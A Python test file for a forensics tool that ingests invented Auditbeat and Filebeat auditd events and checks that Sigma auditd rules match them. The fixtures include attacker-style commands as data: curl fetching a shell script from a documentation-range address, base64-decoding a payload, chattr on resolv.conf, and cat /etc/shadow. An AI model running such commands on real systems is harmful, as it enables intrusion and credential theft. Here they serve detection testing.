"""Linux audit events shipped to Elastic by Auditbeat, Elastic Agent and Filebeat, read so
the Sigma auditd rules match them as they match audit.log.

Every document here is invented: hosts, users, paths and commands are made up, and
addresses are documentation ranges.
"""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

from tracewright.detect.sigma import compile_rule
from tracewright.ingest.elastic_auditd import audit_records
from tracewright.ingest.run import ingest_paths
from tracewright.store import CaseStore

_PASSWORD = "Synth" + "Value9x"
_TIME = "2026-12-07T19:00:00.500Z"


def _auditbeat_exec() -> dict[str, Any]:
    """One execve as Auditbeat and auditd_manager store it: one document for the event."""
    return {
        "@timestamp": _TIME,
        "event": {"dataset": "auditd_manager.auditd", "action": "executed", "outcome": "success"},
        "host": {"name": "web-01.corp.example"},
        "auditd": {
            "message_type": "syscall",
            "sequence": 4410,
            "result": "success",
            "session": "5",
            "user": {"audit": {"id": "1000", "name": "jordan"}},
            "data": {"syscall": "execve", "a0": "55d0", "a1": "55d1", "exit": "0", "tty": "pts0"},
            "paths": [
                {"name": "/usr/bin/curl", "nametype": "NORMAL", "inode": "4410"},
                {"name": "/lib64/ld-linux-x86-64.so.2", "nametype": "NORMAL"},
            ],
        },
        "process": {
            "executable": "/usr/bin/curl",
            "name": "curl",
            "pid": 881,
            "parent": {"pid": 880},
            "args": ["curl", "-u", f"svc:{_PASSWORD}", "http://192.0.2.80/a.sh"],
            "working_directory": "/tmp",
        },
        "user": {"id": "0", "name": "root"},
    }


def _filebeat_records() -> list[dict[str, Any]]:
    """The same kind of event as Filebeat's auditd module stores it: one document per
    record, the second with dotted field names as some exports write them."""
    return [
        {
            "@timestamp": _TIME,
            "event": {"dataset": "auditd.log", "outcome": "success"},
            "host": {"name": "web-02.corp.example"},
            "auditd": {
                "log": {
                    "record_type": "SYSCALL",
                    "sequence": 912,
                    "syscall": "execve",
                    "success": True,
                    "a0": "7f09",
                    "ses": "3",
                    "key": "exec",
                }
            },
            "process": {"executable": "/usr/bin/base64", "name": "base64", "pid": 77},
            "user": {"id": "0", "audit": {"id": "1001"}},
        },
        {
            "@timestamp": _TIME,
            "event.dataset": "auditd.log",
            "auditd.log.record_type": "EXECVE",
            "auditd.log.sequence": 912,
            "process.args": ["base64", "-d", "/tmp/payload.b64"],
        },
        {
            "@timestamp": _TIME,
            "event": {"dataset": "auditd.log", "outcome": "failure"},
            "auditd": {"log": {"record_type": "USER_LOGIN", "sequence": 913, "op": "login", "acct": "casey"}},
            "source": {"address": "198.51.100.7"},
            "user": {"id": "1002", "audit": {"id": "1002"}},
        },
    ]


def _raw_lines_doc() -> dict[str, Any]:
    """An Auditbeat document that kept the original lines (include_raw_message)."""
    doc = _auditbeat_exec()
    doc["auditd"]["sequence"] = 4411
    doc["auditd"]["messages"] = [
        "type=SYSCALL msg=audit(1796670000.500:4411): arch=c000003e syscall=59 success=yes exit=0 a0=55d0"
        ' a1=55d1 a2=55d2 a3=0 items=1 ppid=880 pid=882 auid=1000 uid=0 euid=0 ses=5 comm="chattr"'
        ' exe="/usr/bin/chattr" key="perm"',
        'type=EXECVE msg=audit(1796670000.500:4411): argc=3 a0="chattr" a1="-i" a2="/etc/resolv.conf"',
        'type=PATH msg=audit(1796670000.500:4411): item=0 name="/usr/bin/chattr" nametype=NORMAL',
    ]
    return doc


def _ingest(tmp_path: Path, docs: list[dict[str, Any]]) -> tuple[CaseStore, Any]:
    logs = tmp_path / "logs"
    logs.mkdir()
    (logs / "audit.ndjson").write_text("".join(json.dumps(doc) + "\n" for doc in docs), encoding="utf-8")
    store = CaseStore(tmp_path / "case.duckdb")
    report = ingest_paths(store, [logs], workers=0)
    store.rebuild_deduped(force=True)
    return store, report


def _matches(store: CaseStore, detection: dict[str, Any]) -> list[tuple[str, int]]:
    compiled = compile_rule(
        {
            "title": "auditd",
            "logsource": {"product": "linux", "service": "auditd"},
            "detection": {**detection, "condition": "s"},
        }
    )
    assert compiled.unknown_fields == []
    rows = store.execute(
        f"SELECT event_code, src_line FROM events_deduped WHERE {compiled.where_sql} ORDER BY src_line, event_code",
        compiled.params,
    ).fetchall()
    return [(str(code), int(line)) for code, line in rows]


def test_auditbeat_event_becomes_its_syscall_execve_and_path_records(tmp_path: Path) -> None:
    store, report = _ingest(tmp_path, [_auditbeat_exec()])
    assert (report.records, report.stored, report.malformed) == (1, 4, 0)
    rows = store.execute(
        "SELECT event_code, log_product, log_service, event_provider, event_dataset, user_name, user_id,"
        " session_id, process_name, event_outcome, host_name FROM events ORDER BY event_code, file_path"
    ).fetchall()
    common = ("linux", "auditd", "elastic", "auditd_manager.auditd", "jordan", "1000", "5")
    end = ("success", "web-01.corp.example")
    # An EXECVE record names its program by its first argument, as for audit.log.
    assert rows == [
        ("EXECVE", *common, "curl", *end),
        ("PATH", *common, "/usr/bin/curl", *end),
        ("PATH", *common, "/usr/bin/curl", *end),
        ("SYSCALL", *common, "/usr/bin/curl", *end),
    ]


def test_auditd_rules_read_auditbeat_fields_under_audit_log_names(tmp_path: Path) -> None:
    store, _report = _ingest(tmp_path, [_auditbeat_exec()])
    assert _matches(store, {"s": {"type": "EXECVE", "a0": "curl", "a3|contains": "192.0.2.80"}}) == [("EXECVE", 1)]
    assert _matches(store, {"s": {"type": "SYSCALL", "SYSCALL": "execve", "exe": "/usr/bin/curl"}}) == [("SYSCALL", 1)]
    assert _matches(store, {"s": {"type": "SYSCALL", "comm": "curl", "success": "yes", "auid": "1000"}}) == [
        ("SYSCALL", 1)
    ]
    assert _matches(store, {"s": {"type": "PATH", "name": "/usr/bin/curl", "nametype": "NORMAL"}}) == [("PATH", 1)]


def test_auditbeat_rule_key_comes_back_from_the_tags(tmp_path: Path) -> None:
    keyed = _auditbeat_exec()
    # Auditbeat puts the rule key in tags; the agent and Logstash add tags of their own.
    keyed["tags"] = ["preserve_original_event", "susp_activity", "forwarded", "_grokparsefailure"]
    two_keys = _auditbeat_exec()
    two_keys["tags"] = ["net", "exec", "net"]
    store, _report = _ingest(tmp_path, [keyed, two_keys])
    assert _matches(store, {"s": {"type": "SYSCALL", "key": "susp_activity"}}) == [("SYSCALL", 1)]
    # Only the main record carries the key, as in audit.log.
    assert _matches(store, {"s": {"key": "susp_activity"}}) == [("SYSCALL", 1)]
    # Several keys read as audit.log writes a key list: one value, separated by spaces.
    assert _matches(store, {"s": {"key": "net exec"}}) == [("SYSCALL", 2)]


def test_tags_that_hold_no_rule_key_set_none(tmp_path: Path) -> None:
    collector_only = _auditbeat_exec()
    collector_only["tags"] = ["auditd_manager-auditd", "preserve_original_event", "beats_input_raw_event"]
    odd = _auditbeat_exec()
    odd["tags"] = [None, 7, {"k": "v"}, ""]
    not_a_list = _auditbeat_exec()
    not_a_list["tags"] = {"key": "susp_activity"}
    store, report = _ingest(tmp_path, [collector_only, odd, not_a_list])
    assert report.malformed == 0
    keys = [record["fields"].get("key") for doc in (collector_only, odd, not_a_list) for record in audit_records(doc)]
    assert keys == [None] * 12
    assert _matches(store, {"s": {"type": "SYSCALL", "key|contains": "a"}}) == []


def test_auditbeat_arguments_are_masked_like_audit_log_arguments(tmp_path: Path) -> None:
    store, _report = _ingest(tmp_path, [_auditbeat_exec()])
    command, extra = store.execute(
        "SELECT process_command_line, extra FROM events WHERE event_code = 'EXECVE'"
    ).fetchone() or ("", "")
    assert command.startswith("curl -u svc:") and _PASSWORD not in command
    assert json.loads(extra)["a2"].startswith("svc:") and _PASSWORD not in extra
    rows = store.execute("SELECT * FROM events").fetchall()
    assert _PASSWORD not in json.dumps(rows, default=str)


def test_filebeat_records_get_back_the_fields_moved_to_ecs(tmp_path: Path) -> None:
    store, report = _ingest(tmp_path, _filebeat_records())
    assert (report.records, report.stored) == (3, 3)
    assert _matches(store, {"s": {"type": "SYSCALL", "exe": "/usr/bin/base64", "key": "exec", "uid": "0"}}) == [
        ("SYSCALL", 1)
    ]
    assert _matches(store, {"s": {"type": "EXECVE", "a0": "base64", "a1": "-d"}}) == [("EXECVE", 2)]
    assert _matches(store, {"s": {"type": "USER_LOGIN", "acct": "casey", "res": "failed"}}) == [("USER_LOGIN", 3)]
    rows = store.execute(
        "SELECT event_code, user_name, process_command_line, event_outcome, source_ip FROM events ORDER BY src_line"
    ).fetchall()
    assert rows == [
        ("SYSCALL", "uid 1001", None, "success", None),
        ("EXECVE", None, "base64 -d /tmp/payload.b64", "unknown", None),
        ("USER_LOGIN", "casey", None, "failure", "198.51.100.7"),
    ]


def test_user_space_record_keeps_its_own_uid_not_the_login_user(tmp_path: Path) -> None:
    # Both collectors put the login user in user.id for a user-space record, which is not
    # the record's uid, so a user-space record gets no uid from it.
    records = audit_records(_filebeat_records()[2])
    assert "uid" not in records[0]["fields"]
    assert records[0]["fields"]["auid"] == "1002"


def test_original_lines_are_read_when_the_document_kept_them(tmp_path: Path) -> None:
    store, report = _ingest(tmp_path, [_raw_lines_doc()])
    assert report.stored == 3
    assert _matches(store, {"s": {"type": "EXECVE", "a0": "chattr", "a2": "/etc/resolv.conf"}}) == [("EXECVE", 1)]
    assert _matches(store, {"s": {"type": "SYSCALL", "key": "perm", "syscall": "59"}}) == [("SYSCALL", 1)]
    # The lines name the login user by number; the collector's lookup names it.
    names = store.execute("SELECT DISTINCT user_name FROM events").fetchall()
    assert names == [("jordan",)]


def test_event_original_line_is_read(tmp_path: Path) -> None:
    doc = {
        "@timestamp": _TIME,
        "event": {
            "dataset": "auditd.log",
            "original": 'type=EXECVE msg=audit(1796670000.700:95): argc=2 a0="cat" a1="/etc/shadow"',
        },
        "auditd": {"log": {"record_type": "EXECVE", "sequence": 95}},
        "process": {"args": ["cat", "/etc/shadow"]},
    }
    store, report = _ingest(tmp_path, [doc])
    assert report.stored == 1
    assert _matches(store, {"s": {"type": "EXECVE", "a1": "/etc/shadow"}}) == [("EXECVE", 1)]


def test_lines_that_are_not_audit_records_fall_back_to_the_fields() -> None:
    doc = _auditbeat_exec()
    doc["auditd"]["messages"] = ["not an audit line", 42]
    kinds = [record["type"] for record in audit_records(doc)]
    assert kinds == ["SYSCALL", "EXECVE", "PATH", "PATH"]


def test_odd_documents_are_stored_without_failing(tmp_path: Path) -> None:
    no_time = _auditbeat_exec()
    no_time["@timestamp"] = "not a time"
    odd_shapes = _auditbeat_exec()
    odd_shapes["process"]["args"] = ["sh", None, {"x": 1}, 7]
    odd_shapes["auditd"]["paths"] = ["not an object", {"name": {"nested": "/tmp/x"}}]
    odd_shapes["auditd"]["data"] = "not an object"
    many_paths = _auditbeat_exec()
    many_paths["auditd"]["paths"] = [{"name": f"/tmp/f{index}"} for index in range(500)]
    store, report = _ingest(tmp_path, [no_time, odd_shapes, many_paths])
    assert report.malformed == 0
    # A document whose time cannot be read is kept as an ordinary Elastic event.
    assert store.execute("SELECT count(*) FROM events WHERE src_line = 1").fetchone() == (1,)
    assert _matches(store, {"s": {"type": "EXECVE", "a0": "sh", "a3": "7"}}) == [("EXECVE", 2)]
    paths = store.execute("SELECT count(*) FROM events WHERE src_line = 3 AND event_code = 'PATH'").fetchone()
    assert paths == (64,)


def test_other_elastic_documents_are_left_alone(tmp_path: Path) -> None:
    doc = {
        "@timestamp": _TIME,
        "event": {"dataset": "system.auth", "action": "ssh_login", "outcome": "success"},
        "user": {"name": "casey"},
        "process": {"name": "sshd", "args": ["sshd"]},
    }
    store, report = _ingest(tmp_path, [doc])
    assert report.stored == 1
    assert store.execute("SELECT log_service, event_provider FROM events").fetchall() == [("auth", "elastic")]
